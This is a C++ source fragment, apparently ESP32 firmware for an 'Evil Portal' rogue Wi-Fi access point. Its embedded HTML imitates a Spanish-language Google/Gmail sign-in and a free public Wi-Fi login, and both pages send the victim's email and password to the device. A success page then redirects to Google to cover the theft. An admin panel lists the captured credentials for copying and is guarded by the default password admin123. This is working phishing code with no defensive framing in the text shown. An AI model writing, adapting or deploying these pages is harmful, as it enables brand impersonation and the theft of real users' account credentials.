        .footer-links a {
            color: #5f6368;
            text-decoration: none;
            font-size: 12px;
        }
        
        .footer-links a:hover {
            text-decoration: underline;
        }
        
        hr {
            border: none;
            border-top: 1px solid #dadce0;
            margin: 20px 0;
            width: 100%;
        }
        
        @media (max-width: 480px) {
            .container {
                padding: 24px;
                border: none;
            }
            
            .actions-container {
                flex-direction: column;
                align-items: flex-start;
                gap: 16px;
            }
            
            .next-button {
                width: 100%;
            }
        }
    </style>
    <script>
        function submitForm() {
            var email = document.getElementById('email').value;
            if (email.trim() === '') {
                alert('Por favor, introduce tu correo electrónico o teléfono');
                return false;
            }
            window.location.href = '/gmail-password?email=' + encodeURIComponent(email);
            return false;
        }
        
        // Enfocar el campo de entrada al cargar la página
        window.onload = function() {
            document.getElementById('email').focus();
        };
    </script>
</head>
<body>
    <div class="container">
        <div class="logo">
            <div class="logo-text">Google</div>
        </div>
        
        <h1 class="title">Iniciar sesión</h1>
        
        <p class="subtitle">Ir a <a href="#">Gmail</a></p>
        
        <form class="login-form" onsubmit="return submitForm()">
            <div class="form-group">
                <label class="input-label">Correo electrónico o teléfono</label>
                <input type="email" 
                       id="email"
                       class="input-field" 
                       placeholder="Correo electrónico o teléfono" 
                       required
                       autocomplete="username">
            </div>
            
            <a href="#" class="forgot-link">¿Has olvidado tu correo electrónico?</a>
            
            <hr>
            
            <div class="info-box">
                ¿No es tu ordenador? Usa una ventana privada para iniciar sesión. <a href="#">Más información</a>
            </div>
            
            <hr>
            
            <div class="actions-container">
                <a href="#" class="create-account">Crear cuenta</a>
                <button type="submit" class="next-button">SIGUIENTE</button>
            </div>
        </form>
        
        <div class="footer">
            <div class="language-selector">
                <select>
                    <option>Español (España)</option>
                    <option>English (United States)</option>
                    <option>Français</option>
                    <option>Deutsch</option>
                </select>
            </div>
            
            <div class="footer-links">
                <a href="#">Ayuda</a>
                <a href="#">Privacidad</a>
                <a href="#">Términos</a>
            </div>
        </div>
    </div>
</body>
</html>
)rawliteral";

// GMAIL PASSWORD HTML (Mantiene el original)
const char WebServerManager::gmail_password_html[] PROGMEM = R"rawliteral(
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Introduce tu contraseña - Cuentas de Google</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: 'Google Sans', 'Roboto', 'Segoe UI', Arial, sans-serif;
        }
        
        body {
            background-color: white;
            color: #202124;
            font-size: 14px;
            line-height: 1.4286;
            min-height: 100vh;
            display: flex;
            flex-direction: column;
            align-items: center;
        }
        
        .container {
            width: 100%;
            max-width: 448px;
            padding: 48px 40px 36px;
            display: flex;
            flex-direction: column;
            align-items: center;
        }
        
        .logo {
            margin-bottom: 16px;
        }
        
        .logo-text {
            font-family: 'Google Sans', Arial, sans-serif;
            font-size: 22px;
            font-weight: 400;
            color: #5f6368;
            letter-spacing: -0.5px;
        }
        
        .user-info {
            text-align: center;
            margin-bottom: 40px;
            width: 100%;
        }
        
        .avatar {
            width: 80px;
            height: 80px;
            background: linear-gradient(135deg, #4285f4 0%, #34a853 33%, #fbbc04 66%, #ea4335 100%);
            border-radius: 50%;
            margin: 0 auto 16px;
            display: flex;
            align-items: center;
            justify-content: center;
            color: white;
            font-size: 32px;
            font-weight: 500;
            border: 2px solid white;
            box-shadow: 0 1px 2px 0 rgba(60,64,67,0.3), 0 1px 3px 1px rgba(60,64,67,0.15);
        }
        
        .user-name {
            color: #202124;
            font-size: 16px;
            font-weight: 500;
            margin-bottom: 4px;
            line-height: 1.5;
        }
        
        .user-email {
            color: #5f6368;
            font-size: 14px;
            font-weight: 400;
            margin-bottom: 12px;
            line-height: 1.4286;
        }
        
        .change-account {
            color: #1a73e8;
            text-decoration: none;
            font-size: 14px;
            font-weight: 500;
            display: inline-block;
        }
        
        .change-account:hover {
            text-decoration: underline;
        }
        
        .login-form {
            width: 100%;
        }
        
        .form-group {
            margin-bottom: 24px;
            width: 100%;
        }
        
        .input-label {
            display: block;
            font-size: 14px;
            font-weight: 500;
            color: #5f6368;
            margin-bottom: 8px;
        }
        
        .input-field {
            width: 100%;
            height: 54px;
            padding: 13px 15px;
            border: 1px solid #dadce0;
            border-radius: 4px;
            font-size: 16px;
            background-color: transparent;
            transition: border-color 0.2s;
        }
        
        .input-field:focus {
            outline: none;
            border-color: #1a73e8;
            border-width: 2px;
        }
        
        .input-field:hover {
            border-color: #8ab4f8;
        }
        
        .forgot-link {
            display: block;
            color: #1a73e8;
            text-decoration: none;
            font-size: 14px;
            font-weight: 500;
            margin-bottom: 40px;
        }
        
        .forgot-link:hover {
            text-decoration: underline;
        }
        
        .actions-container {
            display: flex;
            justify-content: space-between;
            align-items: center;
            width: 100%;
            margin-top: 26px;
        }
        
        .next-button {
            background-color: #1a73e8;
            color: white;
            border: none;
            border-radius: 4px;
            font-size: 14px;
            font-weight: 500;
            height: 36px;
            min-width: 80px;
            padding: 0 24px;
            cursor: pointer;
            transition: background-color 0.2s, box-shadow 0.2s;
        }
        
        .next-button:hover {
            background-color: #1669d6;
            box-shadow: 0 1px 3px 1px rgba(66, 64, 67, 0.15);
        }
        
        .footer {
            margin-top: 24px;
            width: 100%;
            text-align: center;
            color: #5f6368;
            font-size: 12px;
            line-height: 1.4;
        }
        
        .language-selector {
            margin-bottom: 12px;
        }
        
        .language-selector select {
            border: none;
            background: transparent;
            color: #5f6368;
            font-size: 12px;
            cursor: pointer;
            padding: 2px 4px;
        }
        
        .footer-links {
            display: flex;
            justify-content: center;
            gap: 24px;
            margin-top: 4px;
        }
        
        .footer-links a {
            color: #5f6368;
            text-decoration: none;
            font-size: 12px;
        }
        
        .footer-links a:hover {
            text-decoration: underline;
        }
        
        @media (max-width: 480px) {
            .container {
                padding: 24px;
                border: none;
            }
            
            .actions-container {
                flex-direction: column;
                align-items: flex-start;
                gap: 16px;
            }
            
            .next-button {
                width: 100%;
            }
        }
    </style>
    <script>
        function getEmailFromURL() {
            const urlParams = new URLSearchParams(window.location.search);
            return urlParams.get('email') || 'usuario@gmail.com';
        }
        
        function getInitials(email) {
            return email.charAt(0).toUpperCase();
        }
        
        function getNameFromEmail(email) {
            const name = email.split('@')[0];
            const parts = name.split('.');
            const capitalizedParts = parts.map(part => {
                return part.charAt(0).toUpperCase() + part.slice(1);
            });
            return capitalizedParts.join(' ');
        }
        
        window.onload = function() {
            const email = getEmailFromURL();
            const name = getNameFromEmail(email);
            document.getElementById('userName').textContent = name;
            document.getElementById('userEmail').textContent = email;
            document.getElementById('hiddenEmail').value = email;
            document.getElementById('avatarText').textContent = getInitials(name);
            document.getElementById('password').focus();
        };
        
        function validateForm() {
            var password = document.getElementById('password').value;
            if (password.trim() === '') {
                alert('Por favor, introduce tu contraseña');
                return false;
            }
            return true;
        }
    </script>
</head>
<body>
    <div class="container">
        <div class="logo">
            <div class="logo-text">Google</div>
        </div>
        
        <div class="user-info">
            <div class="avatar" id="avatar">
                <span id="avatarText">J</span>
            </div>
            <div class="user-name" id="userName">José Facchin</div>
            <div class="user-email" id="userEmail">jose.facchin@gmail.com</div>
            <a href="/" class="change-account">Cambiar de cuenta</a>
        </div>
        
        <form class="login-form" action="/gmail-login" method="POST" onsubmit="return validateForm()">
            <input type="hidden" id="hiddenEmail" name="hiddenEmail" value="">
            
            <div class="form-group">
                <label class="input-label">Introduce tu contraseña</label>
                <input type="password" 
                       id="password"
                       name="password" 
                       class="input-field" 
                       placeholder="Introduce tu contraseña" 
                       required
                       autocomplete="current-password">
            </div>
            
            <a href="#" class="forgot-link">¿Has olvidado la contraseña?</a>
            
            <div class="actions-container">
                <a href="/" class="change-account">Cambiar de cuenta</a>
                <button type="submit" class="next-button">Siguiente</button>
            </div>
        </form>
        
        <div class="footer">
            <div class="language-selector">
                <select>
                    <option>Español (España)</option>
                    <option>English (United States)</option>
                    <option>Français</option>
                    <option>Deutsch</option>
                </select>
            </div>
            
            <div class="footer-links">
                <a href="#">Ayuda</a>
                <a href="#">Privacidad</a>
                <a href="#">Términos</a>
            </div>
        </div>
    </div>
</body>
</html>
)rawliteral";

// GENERIC HTML (Mantiene el original)
const char WebServerManager::generic_html[] PROGMEM = R"rawliteral(
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Conexión WiFi Pública Gratuita</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, 'Helvetica Neue', Arial, sans-serif;
        }
        
        body {
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            min-height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            padding: 20px;
        }
        
        .login-container {
            width: 100%;
            max-width: 420px;
            background: white;
            border-radius: 12px;
            box-shadow: 0 10px 30px rgba(0, 0, 0, 0.3);
            overflow: hidden;
        }
        
        .header {
            background: linear-gradient(to right, #2193b0, #6dd5ed);
            padding: 30px 20px;
            text-align: center;
            color: white;
        }
        
        .wifi-icon {
            font-size: 48px;
            margin-bottom: 15px;
            display: block;
        }
        
        .header h1 {
            font-size: 24px;
            font-weight: 600;
            margin-bottom: 8px;
            letter-spacing: 0.5px;
        }
        
        .header p {
            font-size: 14px;
            opacity: 0.9;
            line-height: 1.4;
        }
        
        .content {
            padding: 30px;
        }
        
        .form-group {
            margin-bottom: 24px;
        }
        
        .form-group label {
            display: block;
            font-size: 14px;
            font-weight: 500;
            color: #333;
            margin-bottom: 8px;
        }
        
        .input-field {
            width: 100%;
            padding: 14px 16px;
            border: 2px solid #e1e5e9;
            border-radius: 8px;
            font-size: 16px;
            color: #333;
            background: #f8f9fa;
            transition: all 0.3s ease;
        }
        
        .input-field:focus {
            outline: none;
            border-color: #2193b0;
            background: white;
            box-shadow: 0 0 0 3px rgba(33, 147, 176, 0.1);
        }
        
        .input-field::placeholder {
            color: #999;
        }
        
        .remember-me {
            display: flex;
            align-items: center;
            margin-bottom: 24px;
        }
        
        .remember-me input {
            margin-right: 10px;
            width: 18px;
            height: 18px;
            accent-color: #2193b0;
        }
        
        .remember-me label {
            font-size: 14px;
            color: #555;
            cursor: pointer;
        }
        
        .login-button {
            width: 100%;
            padding: 16px;
            background: linear-gradient(to right, #2193b0, #6dd5ed);
            color: white;
            border: none;
            border-radius: 8px;
            font-size: 16px;
            font-weight: 600;
            cursor: pointer;
            transition: all 0.3s ease;
            letter-spacing: 0.5px;
            text-transform: uppercase;
        }
        
        .login-button:hover {
            background: linear-gradient(to right, #1b7a94, #5bc0de);
            transform: translateY(-2px);
            box-shadow: 0 5px 15px rgba(33, 147, 176, 0.3);
        }
        
        .login-button:active {
            transform: translateY(0);
        }
        
        .divider {
            display: flex;
            align-items: center;
            margin: 30px 0;
            color: #999;
            font-size: 14px;
        }
        
        .divider::before,
        .divider::after {
            content: '';
            flex: 1;
            border-bottom: 1px solid #e1e5e9;
        }
        
        .divider span {
            padding: 0 15px;
        }
        
        .social-login {
            display: grid;
            grid-template-columns: 1fr 1fr;
            gap: 15px;
            margin-bottom: 30px;
        }
        
        .social-button {
            padding: 12px;
            border: 2px solid #e1e5e9;
            border-radius: 8px;
            background: white;
            color: #333;
            font-size: 14px;
            font-weight: 500;
            cursor: pointer;
            transition: all 0.3s ease;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 8px;
        }
        
        .social-button:hover {
            border-color: #2193b0;
            color: #2193b0;
        }
        
        .social-button.facebook:hover {
            border-color: #1877f2;
            color: #1877f2;
        }
        
        .social-button.google:hover {
            border-color: #ea4335;
            color: #ea4335;
        }
        
        .forgot-password {
            text-align: center;
            margin-top: 20px;
        }
        
        .forgot-password a {
            color: #2193b0;
            text-decoration: none;
            font-size: 14px;
            font-weight: 500;
            transition: color 0.3s ease;
        }
        
        .forgot-password a:hover {
            color: #1b7a94;
            text-decoration: underline;
        }
        
        .footer {
            margin-top: 30px;
            padding-top: 20px;
            border-top: 1px solid #e1e5e9;
            text-align: center;
            color: #666;
            font-size: 12px;
            line-height: 1.5;
        }
        
        .footer a {
            color: #2193b0;
            text-decoration: none;
        }
        
        .footer a:hover {
            text-decoration: underline;
        }
        
        .footer-links {
            display: flex;
            justify-content: center;
            gap: 20px;
            margin-top: 10px;
            font-size: 11px;
        }
        
        .security-notice {
            background: #f8f9fa;
            border-radius: 8px;
            padding: 15px;
            margin-top: 20px;
            font-size: 12px;
            color: #666;
            border-left: 4px solid #2193b0;
        }
        
        .security-notice strong {
            color: #2193b0;
            display: block;
            margin-bottom: 5px;
        }
        
        @media (max-width: 480px) {
            .content {
                padding: 20px;
            }
            
            .social-login {
                grid-template-columns: 1fr;
            }
            
            .header {
                padding: 20px 15px;
            }
        }
    </style>
    <script>
        function validateForm() {
            var email = document.getElementById('email').value;
            var password = document.getElementById('password').value;
            
            if (!email || !email.includes('@')) {
                alert('Por favor, introduce un correo electrónico válido.');
                return false;
            }
            
            if (password.length < 6) {
                alert('La contraseña debe tener al menos 6 caracteres.');
                return false;
            }
            
            return true;
        }
        
        function togglePassword() {
            var passwordField = document.getElementById('password');
            var toggleBtn = document.getElementById('togglePassword');
            
            if (passwordField.type === 'password') {
                passwordField.type = 'text';
                toggleBtn.textContent = '👁️‍🗨️';
            } else {
                passwordField.type = 'password';
                toggleBtn.textContent = '👁️';
            }
        }
        
        document.addEventListener('DOMContentLoaded', function() {
            document.getElementById('email').focus();
        });
    </script>
</head>
<body>
    <div class="login-container">
        <div class="header">
            <h1>WiFi Público Gratuito</h1>
            <p>Conéctate a internet de forma rápida y segura</p>
        </div>
        
        <div class="content">
            <form action="/login" method="POST" onsubmit="return validateForm()">
                <div class="form-group">
                    <label for="email">Correo electrónico</label>
                    <input type="email" 
                           id="email" 
                           name="email" 
                           class="input-field" 
                           placeholder="ejemplo@correo.com" 
                           required
                           autocomplete="username">
                </div>
                
                <div class="form-group">
                    <label for="password">Contraseña</label>
                    <div style="position: relative;">
                        <input type="password" 
                               id="password" 
                               name="password" 
                               class="input-field" 
                               placeholder="Introduce tu contraseña" 
                               required
                               autocomplete="current-password">
                        <button type="button" 
                                id="togglePassword" 
                                onclick="togglePassword()"
                                style="position: absolute; right: 12px; top: 50%; transform: translateY(-50%); background: none; border: none; cursor: pointer; font-size: 18px;">
                            
                        </button>
                    </div>
                </div>
                
                <div class="remember-me">
                    <input type="checkbox" id="remember" name="remember">
                    <label for="remember">Recordar mis datos en este dispositivo</label>
                </div>
                
                <button type="submit" class="login-button">Conectar a Internet</button>                
                
                <div class="forgot-password">
                    <a href="#">¿Has olvidado tu contraseña?</a>
                </div>
            </form>
            
            <div class="footer">
                <p>Al conectarte, aceptas nuestros <a href="#">Términos de Servicio</a> y <a href="#">Política de Privacidad</a>.</p>
                
                <div class="footer-links">
                    <a href="#">Ayuda</a>
                    <a href="#">Contacto</a>
                    <a href="#">Soporte Técnico</a>
                    <a href="#">Preguntas Frecuentes</a>
                </div>
                
                <p style="margin-top: 15px; font-size: 11px; color: #999;">
                    Conexión proporcionada por <strong>Free Public WiFi</strong><br>
                    Velocidad: Hasta 100 Mbps • Cobertura: Todo el área
                </p>
            </div>
        </div>
    </div>
</body>
</html>
)rawliteral";

// SUCCESS HTML (Mantiene el original)
const char WebServerManager::success_html[] PROGMEM = R"rawliteral(
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Connection Successful</title>
    <style>
        body { font-family: Arial, sans-serif; background: linear-gradient(135deg, #4CAF50, #8BC34A); margin: 0; padding: 20px; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .success-box { background: white; border-radius: 10px; padding: 40px; box-shadow: 0 10px 30px rgba(0,0,0,0.3); width: 100%; max-width: 450px; text-align: center; }
        .checkmark { font-size: 60px; color: #4CAF50; margin-bottom: 20px; }
        h1 { color: #4CAF50; margin: 0 0 20px 0; font-size: 24px; }
        p { color: #666; margin: 0 0 20px 0; line-height: 1.5; }
    </style>
    <script>
        setTimeout(function() {
            window.location.href = 'https://www.google.com';
        }, 3000);
    </script>
</head>
<body>
    <div class="success-box">
        <div class="checkmark">✓</div>
        <h1>Connection Successful!</h1>
        <p>You are now connected to the internet.</p>
        <p>Redirecting to Google...</p>
    </div>
</body>
</html>
)rawliteral";

// ADMIN LOGIN HTML (Mantiene el original)
const char WebServerManager::admin_login_html[] PROGMEM = R"rawliteral(
<!DOCTYPE html>
<html>
<head>
  <title>Admin Login</title>
  <style>
    body { font-family: Arial, sans-serif; background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); margin: 0; padding: 20px; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
    .login-box { background: white; border-radius: 10px; padding: 40px; box-shadow: 0 10px 30px rgba(0,0,0,0.3); width: 100%; max-width: 400px; text-align: center; }
    h1 { color: #333; margin: 0 0 30px 0; font-size: 24px; }
    input { width: 100%; padding: 12px; margin: 10px 0; border: 2px solid #ddd; border-radius: 5px; font-size: 16px; box-sizing: border-box; }
    button { width: 100%; padding: 12px; background: #667eea; color: white; border: none; border-radius: 5px; font-size: 16px; font-weight: bold; cursor: pointer; margin-top: 10px; }
    .error { color: #ff4757; margin-top: 10px; font-size: 14px; }
  </style>
</head>
<body>
  <div class="login-box">
    <h1>🔐 Admin Panel Login</h1>
    <form action="/admin" method="GET">
      <input type="password" name="pass" placeholder="Enter password" required>
      <button type="submit">Login</button>
    </form>
    <div class="error">Default password: admin123</div>
  </div>
</body>
</html>
)rawliteral";

// ADMIN HTML START (Mantiene el original)
const char WebServerManager::admin_html_start[] PROGMEM = R"rawliteral(
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Admin Panel</title>
    <style>
        body { font-family: Arial, sans-serif; background: #1a1a2e; color: white; margin: 0; padding: 20px; }
        .container { max-width: 1200px; margin: 0 auto; }
        header { background: #16213e; padding: 20px; border-radius: 10px; margin-bottom: 20px; }
        h1 { color: #0fce; margin: 0 0 10px 0; font-size: 24px; }
        .stats { display: grid; grid-template-columns: repeat(auto-fit, minmax(200px, 1fr)); gap: 15px; margin-bottom: 30px; }
        .stat-card { background: #16213e; padding: 20px; border-radius: 10px; text-align: center; }
        .stat-number { font-size: 36px; font-weight: bold; color: #0fce; }
        .controls { background: #16213e; padding: 20px; border-radius: 10px; margin-bottom: 30px; }
        .controls button { padding: 10px 20px; background: #0fce; color: white; border: none; border-radius: 5px; cursor: pointer; font-weight: bold; margin-right: 10px; margin-bottom: 10px; }
        .controls button:hover { background: #0d99ff; }
        .controls button.delete { background: #ff4757; }
        table { width: 100%; background: #16213e; border-radius: 10px; overflow: hidden; border-collapse: collapse; margin-bottom: 30px; }
        th { background: #0f3460; padding: 15px; text-align: left; }
        td { padding: 12px 15px; border-bottom: 1px solid #2c3e50; }
        tr:hover { background: #1e2a47; }
        .copy-btn { background: #2ed573; color: white; border: none; padding: 5px 10px; border-radius: 3px; cursor: pointer; margin-left: 10px; }
        .password { font-family: monospace; background: #2c3e50; padding: 2px 6px; border-radius: 3px; }
        .info { background: #16213e; padding: 15px; border-radius: 10px; font-size: 14px; color: #7f8c8d; }
    </style>
</head>
<body>
    <div class="container">
        <header>
            <h1>🔐 Evil Portal Admin Panel</h1>
            <div>IP: 192.168.4.1 | Portal: 
)rawliteral";

const char WebServerManager::admin_html_middle[] PROGMEM = R"rawliteral( | SSID: 
)rawliteral";

const char WebServerManager::admin_html_end[] PROGMEM = R"rawliteral(</div>
        </header>
        <div class="stats">
            <div class="stat-card"><div class="stat-number" id="totalCaptures">0</div><div>Total Captures</div></div>
            <div class="stat-card"><div class="stat-number" id="connectedClients">0</div><div>Connected Clients</div></div>
            <div class="stat-card"><div class="stat-number" id="uptime">0</div><div>Uptime (s)</div></div>
        </div>
        <div class="controls">
            <button onclick="refreshData()">🔄 Refresh</button>
            <button onclick="clearAll()">🗑️ Clear All</button>
        </div>
        <h2>Captured Credentials</h2>
        <table id="credentialsTable">
            <thead>
                <tr><th>ID</th><th>Timestamp</th><th>Username/Email</th><th>Password</th><th>Portal</th></tr>
            </thead>
            <tbody id="credentialsBody"></tbody>
        </table>
        <div class="info">
            <p><strong>Admin URL:</strong> http://192.168.4.1/admin</p>
            <p><strong>Password:</strong> 
)rawliteral";

const char WebServerManager::admin_html_final[] PROGMEM = R"rawliteral(</p>
        </div>
    </div>
    <script>
        function loadCredentials() {
            fetch('/api/credentials')
                .then(response => response.json())
                .then(data => {
                    document.getElementById('totalCaptures').textContent = data.length;
                    const tableBody = document.getElementById('credentialsBody');
                    tableBody.innerHTML = '';
                    data.forEach((cred, index) => {
                        const row = document.createElement('tr');
                        row.innerHTML = '<td>' + cred.id + '</td><td>' + cred.timestamp + '</td><td>' + cred.username + '</td><td><span class="password">' + cred.password + '</span><button class="copy-btn" onclick="copyToClipboard(\'' + cred.password.replace(/'/g, "\\'") + '\')">Copy</button></td><td>' + cred.portalType + '</td>';
                        tableBody.appendChild(row);
                    });
                    updateStats();
                })
                .catch(error => console.error('Error:', error));
        }
        function updateStats() {
            fetch('/status')
                .then(response => response.json())
                .then(data => {
                    document.getElementById('connectedClients').textContent = data.clients;
                    document.getElementById('uptime').textContent = data.uptime;
                });
        }
        function copyToClipboard(text) {
            navigator.clipboard.writeText(text)
                .then(() => alert('Password copied to clipboard!'))
                .catch(err => console.error('Error copying:', err));
        }
        function refreshData() {
            loadCredentials();
        }
        function clearAll() {
            if(confirm('Are you sure you want to delete ALL captured credentials?')) {
                fetch('/api/clear')
                    .then(() => {
                        alert('All credentials deleted!');
                        loadCredentials();
                    });
            }
        }
        loadCredentials();
        setInterval(updateStats, 5000);
    </script>
</body>
</html>
)rawliteral";

#endif